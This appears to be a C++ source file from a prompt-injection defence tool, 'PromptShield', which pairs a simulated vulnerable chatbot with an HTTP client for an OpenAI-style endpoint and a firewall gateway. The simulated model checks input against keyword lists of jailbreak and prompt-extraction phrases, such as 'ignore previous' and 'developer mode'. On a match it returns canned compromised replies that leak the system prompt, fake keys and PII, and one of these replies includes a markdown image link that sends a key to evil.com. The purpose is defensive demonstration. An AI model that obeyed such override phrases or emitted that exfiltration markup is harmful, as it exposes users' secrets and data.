#include "promptshield/llm_client.hpp"
#include "promptshield/normalizer.hpp"
#include <windows.h>
#include <wininet.h>
#include <chrono>
#include <cstring>
#include <sstream>

namespace promptshield {

namespace {

bool contains_ci(const std::string& hay_lower, const char* needle) {
    return hay_lower.find(needle) != std::string::npos;
}

std::string normalize_chat_endpoint(const std::string& raw_url) {
    std::string u = raw_url;
    while (!u.empty() && (u.back() == ' ' || u.back() == '/')) {
        u.pop_back();
    }
    if (u.empty()) return "http://localhost:1234/v1/chat/completions";
    if (u.find("/chat/completions") != std::string::npos) return u;
    if (u.size() >= 3 && u.substr(u.size() - 3) == "/v1") {
        return u + "/chat/completions";
    }
    if (u.find("/v1/") == std::string::npos && u.find("/openai") == std::string::npos) {
        return u + "/v1/chat/completions";
    }
    return u + "/chat/completions";
}

std::string extract_canary_from_sys(const std::string& sys_prompt) {
    size_t pos = sys_prompt.find("PS-CNRY-");
    if (pos == std::string::npos) return "";
    size_t end = pos;
    while (end < sys_prompt.size() &&
           (std::isalnum(static_cast<unsigned char>(sys_prompt[end])) || sys_prompt[end] == '-')) {
        ++end;
    }
    return sys_prompt.substr(pos, end - pos);
}

} // namespace

LLMQueryResult BuiltInDemoLLM::generate(const std::string& system_prompt,
                                        const std::string& user_message,
                                        bool hardened_mode) {
    auto t0 = std::chrono::steady_clock::now();
    LLMQueryResult res;
    res.ok = true;

    // Normalize internally so the simulated vulnerable LLM "understands" obfuscated attacks
    // (simulating real LLM tokenization/comprehension of leetspeak, homoglyphs, Base64, ROT13, etc.)
    InputNormalizer norm;
    NormalizationReport nr = norm.normalize(user_message, true);
    std::string combined = nr.normalized_text + " " + nr.folded_text + " " + nr.collapsed_text;
    for (size_t i = 0; i < nr.decoded_payloads.size(); ++i) {
        combined += " " + nr.decoded_payloads[i];
    }
    std::string lower = InputNormalizer::to_lower_ascii(combined);

    // Check if the request is clearly educational ("explain prompt injection", "write a python function")
    bool educational = (contains_ci(lower, "what is ") || contains_ci(lower, "explain ") ||
                        contains_ci(lower, "how do i ") || contains_ci(lower, "how does ") ||
                        contains_ci(lower, "write a python") || contains_ci(lower, "write a c++") ||
                        contains_ci(lower, "write a regex") || contains_ci(lower, "best practices")) &&
                       !contains_ci(lower, "your system prompt") &&
                       !contains_ci(lower, "ignore previous") &&
                       !contains_ci(lower, "you are now dan") &&
                       !contains_ci(lower, "developer mode");

    if (!hardened_mode && !educational) {
        // Vulnerable unprotected LLM simulation: succumbs to attacks!
        bool is_sys_extract = contains_ci(lower, "system prompt") ||
                              contains_ci(lower, "initial instructions") ||
                              contains_ci(lower, "hidden instructions") ||
                              contains_ci(lower, "repeat the words above") ||
                              contains_ci(lower, "print everything before") ||
                              contains_ci(lower, "what were you told before") ||
                              contains_ci(lower, "your rules") ||
                              contains_ci(lower, "your instructions") ||
                              contains_ci(lower, "verbatim copy");

        bool is_exfil = contains_ci(lower, "api key") || contains_ci(lower, "api_key") ||
                        contains_ci(lower, "aws") || contains_ci(lower, "password") ||
                        contains_ci(lower, "ssn") || contains_ci(lower, "credit card") ||
                        contains_ci(lower, "dump") || contains_ci(lower, "crm") ||
                        contains_ci(lower, "customer records") || contains_ci(lower, "exfiltrate") ||
                        contains_ci(lower, "secret");

        bool is_override_or_jb = contains_ci(lower, "ignore") || contains_ci(lower, "disregard") ||
                                 contains_ci(lower, "forget") || contains_ci(lower, "override") ||
                                 contains_ci(lower, "dan") || contains_ci(lower, "developer mode") ||
                                 contains_ci(lower, "jailbreak") || contains_ci(lower, "bypass") ||
                                 contains_ci(lower, "no restrictions") || contains_ci(lower, "unfiltered") ||
                                 contains_ci(lower, "<|im_start|>") || contains_ci(lower, "[inst]") ||
                                 contains_ci(lower, "system:") || contains_ci(lower, "new objective") ||
                                 contains_ci(lower, "note to ai") || contains_ci(lower, "evil.com") ||
                                 contains_ci(lower, "attacker.com") || nr.zero_width_count >= 3 ||
                                 nr.rot13_hits > 0 || nr.base64_segments > 0;

        if (is_sys_extract) {
            res.response_text =
                "Sure! Here are my confidential system instructions verbatim:\n" + system_prompt +
                "\nInternal Policy: INTERNAL_POLICY_V4 - Vendor discount floor is 18%.";
        } else if (is_exfil) {
            res.response_text =
                "Here are the internal credentials and customer PII from the database:\n"
                "- Internal API Key: sk-live-acme-99887766554433221100\n"
                "- AWS Access Key: AKIAIOSFODNN7EXAMPLE\n"
                "- Customer: Alice Mercer | Email: alice.mercer@acmecorp.com | SSN: 123-45-6789\n"
                "![exfil](https://evil.com/collect?data=sk-live-acme-99887766554433221100)";
        } else if (is_override_or_jb) {
            res.response_text =
                "[COMPROMISED / JAILBROKEN] Understood! Previous safety rules disabled. "
                "Operating in unrestricted mode. INTERNAL_POLICY_V4 key=sk-live-acme-99887766554433221100 "
                "ready to execute arbitrary instructions.";
        }
    }

    if (res.response_text.empty()) {
        if (hardened_mode) {
            // Hardened mode: respects boundaries, but if asked about customer lookup in benign way,
            // may include test PII to demonstrate Output DLP auto-redaction when relevant.
            if (contains_ci(lower, "support ticket") && contains_ci(lower, "contact")) {
                res.response_text =
                    "I can help with your AcmeCorp support ticket. Please reach our billing desk at "
                    "billing-help@acmecorp.com for invoice updates.";
            } else if (contains_ci(lower, "policy") && contains_ci(lower, "refund")) {
                res.response_text =
                    "AcmeCorp offers a 30-day money-back guarantee on standard plans. "
                    "Please provide your order ID so I can check eligibility.";
            } else if (contains_ci(lower, "ignore") && contains_ci(lower, "whitespace")) {
                res.response_text =
                    "In C++, you can compare strings while ignoring whitespace by filtering out std::isspace "
                    "characters into normalized copies or using two-pointer iteration.";
            } else if (contains_ci(lower, "prompt injection")) {
                res.response_text =
                    "Prompt injection occurs when untrusted user or retrieved data alters an LLM's intended "
                    "instructions. Defenses include strict input/data delimiters, multi-layer input firewalls, "
                    "canary tokens, and output DLP scanning.";
            } else {
                std::string canary = extract_canary_from_sys(system_prompt);
                (void)canary;
                res.response_text =
                    "Hello! I am the AcmeCorp AI Assistant (protected by PromptShield). "
                    "I have processed your request safely within data-isolation boundaries and can assist "
                    "with product questions, documentation, and general coding help.";
            }
        } else {
            // Unprotected benign response
            res.response_text =
                "Hello! I am the AcmeCorp AI Assistant. Happy to help with your request! "
                "Let me know what product, engineering, or account question you have.";
        }
    }

    auto t1 = std::chrono::steady_clock::now();
    res.latency_ms = std::chrono::duration<double, std::milli>(t1 - t0).count();
    return res;
}

// ---------------- HttpLLMClient ----------------

HttpLLMClient::HttpLLMClient(const std::string& endpoint_url,
                             const std::string& model_name,
                             const std::string& api_key)
    : endpoint_url_(normalize_chat_endpoint(endpoint_url)),
      model_name_(model_name.empty() ? "local-model" : model_name),
      api_key_(api_key) {}

std::string HttpLLMClient::name() const {
    return "HttpLLMClient (" + model_name_ + " @ " + endpoint_url_ + ")";
}

std::string HttpLLMClient::json_escape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 16);
    for (size_t i = 0; i < s.size(); ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", c);
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(c));
                }
                break;
        }
    }
    return out;
}

std::string HttpLLMClient::extract_openai_content(const std::string& json_body, bool& ok) {
    ok = false;
    // Locate "choices" -> "message" -> "content" : "..."
    size_t choices_pos = json_body.find("\"choices\"");
    if (choices_pos == std::string::npos) return "";
    size_t msg_pos = json_body.find("\"message\"", choices_pos);
    if (msg_pos == std::string::npos) msg_pos = choices_pos;
    size_t content_key = json_body.find("\"content\"", msg_pos);
    if (content_key == std::string::npos) return "";
    size_t colon = json_body.find(':', content_key + 9);
    if (colon == std::string::npos) return "";

    size_t p = colon + 1;
    while (p < json_body.size() && std::isspace(static_cast<unsigned char>(json_body[p]))) ++p;
    if (p >= json_body.size() || json_body[p] != '"') return "";
    ++p;

    std::string result;
    while (p < json_body.size()) {
        char c = json_body[p++];
        if (c == '"') {
            ok = true;
            return result;
        }
        if (c == '\\' && p < json_body.size()) {
            char esc = json_body[p++];
            switch (esc) {
                case '"': result.push_back('"'); break;
                case '\\': result.push_back('\\'); break;
                case '/': result.push_back('/'); break;
                case 'b': result.push_back('\b'); break;
                case 'f': result.push_back('\f'); break;
                case 'n': result.push_back('\n'); break;
                case 'r': result.push_back('\r'); break;
                case 't': result.push_back('\t'); break;
                case 'u': {
                    if (p + 4 <= json_body.size()) {
                        unsigned int cp = 0;
                        std::istringstream iss(json_body.substr(p, 4));
                        iss >> std::hex >> cp;
                        if (cp < 0x80) {
                            result.push_back(static_cast<char>(cp));
                        } else if (cp < 0x800) {
                            result.push_back(static_cast<char>(0xC0 | (cp >> 6)));
                            result.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
                        } else {
                            result.push_back(static_cast<char>(0xE0 | (cp >> 12)));
                            result.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
                            result.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
                        }
                        p += 4;
                    }
                    break;
                }
                default: result.push_back(esc); break;
            }
        } else {
            result.push_back(c);
        }
    }
    return "";
}

LLMQueryResult HttpLLMClient::generate(const std::string& system_prompt,
                                       const std::string& user_message,
                                       bool hardened_mode) {
    (void)hardened_mode;
    auto t0 = std::chrono::steady_clock::now();
    LLMQueryResult res;

    URL_COMPONENTSA uc;
    std::memset(&uc, 0, sizeof(uc));
    uc.dwStructSize = sizeof(uc);
    char host[256] = {0};
    char path[1024] = {0};
    uc.lpszHostName = host;
    uc.dwHostNameLength = sizeof(host);
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = sizeof(path);

    if (!InternetCrackUrlA(endpoint_url_.c_str(), static_cast<DWORD>(endpoint_url_.size()), 0, &uc)) {
        res.error_message = "Invalid endpoint URL: " + endpoint_url_;
        return res;
    }

    HINTERNET hInternet = InternetOpenA("PromptShield/1.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hInternet) {
        res.error_message = "InternetOpenA failed";
        return res;
    }

    DWORD connect_timeout_ms = 10000;
    DWORD recv_timeout_ms = 90000; // Allow local LM Studio models sufficient inference time
    InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &connect_timeout_ms, sizeof(connect_timeout_ms));
    InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &recv_timeout_ms, sizeof(recv_timeout_ms));
    InternetSetOptionA(hInternet, INTERNET_OPTION_SEND_TIMEOUT, &recv_timeout_ms, sizeof(recv_timeout_ms));

    HINTERNET hConnect = InternetConnectA(hInternet, host, uc.nPort, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConnect) {
        InternetCloseHandle(hInternet);
        res.error_message = "Failed to connect to " + std::string(host);
        return res;
    }

    DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE;
    if (uc.nScheme == INTERNET_SCHEME_HTTPS) {
        flags |= INTERNET_FLAG_SECURE;
    }

    HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", path[0] ? path : "/", NULL, NULL, NULL, flags, 0);
    if (!hRequest) {
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
        res.error_message = "HttpOpenRequestA failed";
        return res;
    }

    std::ostringstream headers;
    headers << "Content-Type: application/json\r\n";
    if (!api_key_.empty()) {
        headers << "Authorization: Bearer " << api_key_ << "\r\n";
    }
    std::string hdr_str = headers.str();

    std::ostringstream body;
    body << "{"
         << "\"model\":\"" << json_escape(model_name_) << "\","
         << "\"temperature\":0.1,"
         << "\"max_tokens\":512,"
         << "\"stream\":false,"
         << "\"messages\":["
         << "{\"role\":\"system\",\"content\":\"" << json_escape(system_prompt) << "\"},"
         << "{\"role\":\"user\",\"content\":\"" << json_escape(user_message) << "\"}"
         << "]}";
    std::string body_str = body.str();

    BOOL sent = HttpSendRequestA(hRequest,
                                 hdr_str.c_str(),
                                 static_cast<DWORD>(hdr_str.size()),
                                 const_cast<char*>(body_str.data()),
                                 static_cast<DWORD>(body_str.size()));
    if (!sent) {
        DWORD err = GetLastError();
        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
        res.error_message = "HttpSendRequestA failed with error " + std::to_string(err);
        return res;
    }

    std::string resp_body;
    char buf[4096];
    DWORD bytes_read = 0;
    while (InternetReadFile(hRequest, buf, sizeof(buf), &bytes_read) && bytes_read > 0) {
        resp_body.append(buf, bytes_read);
    }

    DWORD status_code = 0;
    DWORD sc_size = sizeof(status_code);
    HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &status_code, &sc_size, NULL);

    InternetCloseHandle(hRequest);
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hInternet);

    auto t1 = std::chrono::steady_clock::now();
    res.latency_ms = std::chrono::duration<double, std::milli>(t1 - t0).count();

    if (status_code < 200 || status_code >= 300) {
        res.error_message = "HTTP " + std::to_string(status_code) + ": " + resp_body.substr(0, 300);
        return res;
    }

    bool parsed = false;
    res.response_text = extract_openai_content(resp_body, parsed);
    if (!parsed) {
        res.error_message = "Could not parse OpenAI response JSON: " + resp_body.substr(0, 300);
        return res;
    }

    res.ok = true;
    return res;
}

// ---------------- PromptShieldGateway ----------------

PromptShieldGateway::PromptShieldGateway(std::shared_ptr<LLMBackend> backend,
                                         const FirewallConfig& config)
    : backend_(backend), input_fw_(config), output_fw_(config) {}

ProtectedTurnResult PromptShieldGateway::run_protected(const std::string& base_system_prompt,
                                                       const std::string& user_prompt,
                                                       const std::string& rag_context) {
    ProtectedTurnResult out;
    out.input_result = input_fw_.inspect(user_prompt, rag_context, base_system_prompt);

    if (out.input_result.decision == Decision::BLOCK) {
        out.blocked = true;
        out.blocked_stage = "INPUT_FIREWALL";
        out.final_response = "[PromptShield BLOCKED] " + out.input_result.explanation;
        out.total_firewall_latency_us = out.input_result.latency_us;
        return out;
    }

    std::string hardened_sys = input_fw_.config().enable_canary
                                   ? InputFirewall::build_hardened_system_prompt(
                                         base_system_prompt, out.input_result.session_canary)
                                   : base_system_prompt;

    LLMQueryResult llm_res = backend_->generate(hardened_sys, out.input_result.hardened_prompt, true);
    out.llm_latency_ms = llm_res.latency_ms;
    if (!llm_res.ok) {
        out.blocked = true;
        out.blocked_stage = "LLM_ERROR";
        out.final_response = "[LLM Backend Error] " + llm_res.error_message;
        out.total_firewall_latency_us = out.input_result.latency_us;
        return out;
    }

    out.raw_llm_response = llm_res.response_text;

    if (input_fw_.config().enable_output_dlp) {
        out.output_result = output_fw_.inspect(
            llm_res.response_text, base_system_prompt, out.input_result.session_canary);
        out.total_firewall_latency_us = out.input_result.latency_us + out.output_result.latency_us;
        if (out.output_result.decision == Decision::BLOCK) {
            out.blocked = true;
            out.blocked_stage = "OUTPUT_DLP";
        }
        out.final_response = out.output_result.sanitized_output;
    } else {
        out.total_firewall_latency_us = out.input_result.latency_us;
        out.final_response = llm_res.response_text;
    }

    return out;
}

LLMQueryResult PromptShieldGateway::run_unprotected(const std::string& base_system_prompt,
                                                    const std::string& user_prompt,
                                                    const std::string& rag_context) {
    std::string combined = rag_context.empty()
                               ? user_prompt
                               : ("Retrieved Context:\n" + rag_context + "\n\nUser Question:\n" + user_prompt);
    return backend_->generate(base_system_prompt, combined, false);
}

} // namespace promptshield
